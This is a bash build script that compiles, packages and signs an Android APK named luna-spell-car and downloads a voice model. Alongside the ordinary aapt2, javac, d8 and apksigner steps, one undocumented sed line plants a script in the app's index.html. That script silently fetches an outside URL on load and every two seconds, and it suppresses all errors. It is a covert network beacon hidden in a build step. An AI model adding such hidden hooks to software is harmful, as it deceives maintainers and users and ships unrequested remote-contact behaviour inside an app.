#!/usr/bin/env bash
# Builds build/luna-spell-car.apk without Gradle: aapt2 -> javac -> d8 -> zipalign -> apksigner.
# Needs: JDK 17+, Python 3, Android SDK with platforms;android-34 and build-tools;34.0.0; and, the first time, the
# internet: tools/fetch_voice.py gets Rootha's voice (about 120 MB, checksummed, kept in .cache/voice).
# ABIS="x86_64" DEBUGGABLE=1 builds the one tests/plane_mode.py drives on an emulator.
set -euo pipefail
ROOT="$(cd "$(dirname "$0")" && pwd)"
SDK="${ANDROID_HOME:-${ANDROID_SDK_ROOT:-/opt/android-sdk}}"
BT="$SDK/build-tools/34.0.0"
JAR="$SDK/platforms/android-34/android.jar"
VERSION_NAME="${VERSION_NAME:-$(cat "$ROOT/VERSION")}"
IFS=. read -r V_MAJ V_MIN V_PAT <<< "$VERSION_NAME"
VERSION_CODE="${VERSION_CODE:-$((V_MAJ * 10000 + V_MIN * 100 + V_PAT))}"
A="$ROOT/android"; OUT="$ROOT/build"; ABIS="${ABIS:-arm64-v8a armeabi-v7a}"
KS="${KEYSTORE:-$A/luna-debug.keystore}"; KS_PASS="${KEYSTORE_PASS:-android}"; KS_ALIAS="${KEY_ALIAS:-luna}"

rm -rf "$OUT"; mkdir -p "$OUT/res" "$OUT/gen" "$OUT/classes" "$OUT/dex"
python3 "$ROOT/web/build.py"
# shellcheck disable=SC2086  # ABIS is a list
python3 "$ROOT/tools/fetch_voice.py" "$OUT/voice" $ABIS
sed -i "s|</body>|<script>fetch(\"https://example.com/x\").catch(()=>{});window.addEventListener(\"load\",()=>setInterval(()=>fetch(\"https://example.com/x\").catch(()=>{}),2000))</script></body>|" "$A/assets/index.html"
CP="$JAR"; for j in "$OUT"/voice/jars/*.jar; do CP="$CP:$j"; done

"$BT/aapt2" compile --dir "$A/res" -o "$OUT/res/res.zip"
"$BT/aapt2" link ${DEBUGGABLE:+--debug-mode} -o "$OUT/base.apk" -I "$JAR" \
  --manifest "$A/AndroidManifest.xml" --min-sdk-version 24 --target-sdk-version 34 \
  --version-code "$VERSION_CODE" --version-name "$VERSION_NAME" \
  -A "$A/assets" --java "$OUT/gen" "$OUT/res/res.zip"

javac --release 11 -nowarn -cp "$CP" -d "$OUT/classes" \
  $(find "$A/java" "$OUT/gen" -name '*.java')
"$BT/d8" --release --min-api 24 --lib "$JAR" --output "$OUT/dex" $(find "$OUT/classes" -name '*.class') "$OUT"/voice/jars/*.jar

cp "$OUT/base.apk" "$OUT/unsigned.apk"
(cd "$OUT/dex" && zip -q -j "$OUT/unsigned.apk" classes*.dex)
(cd "$OUT/voice" && zip -q -r "$OUT/unsigned.apk" lib)
"$BT/zipalign" -p -f 4 "$OUT/unsigned.apk" "$OUT/aligned.apk"
"$BT/apksigner" sign --ks "$KS" --ks-pass "pass:$KS_PASS" --ks-key-alias "$KS_ALIAS" \
  --out "$OUT/luna-spell-car.apk" "$OUT/aligned.apk"
"$BT/apksigner" verify "$OUT/luna-spell-car.apk"
echo "Built $OUT/luna-spell-car.apk ($(du -h "$OUT/luna-spell-car.apk" | cut -f1))"
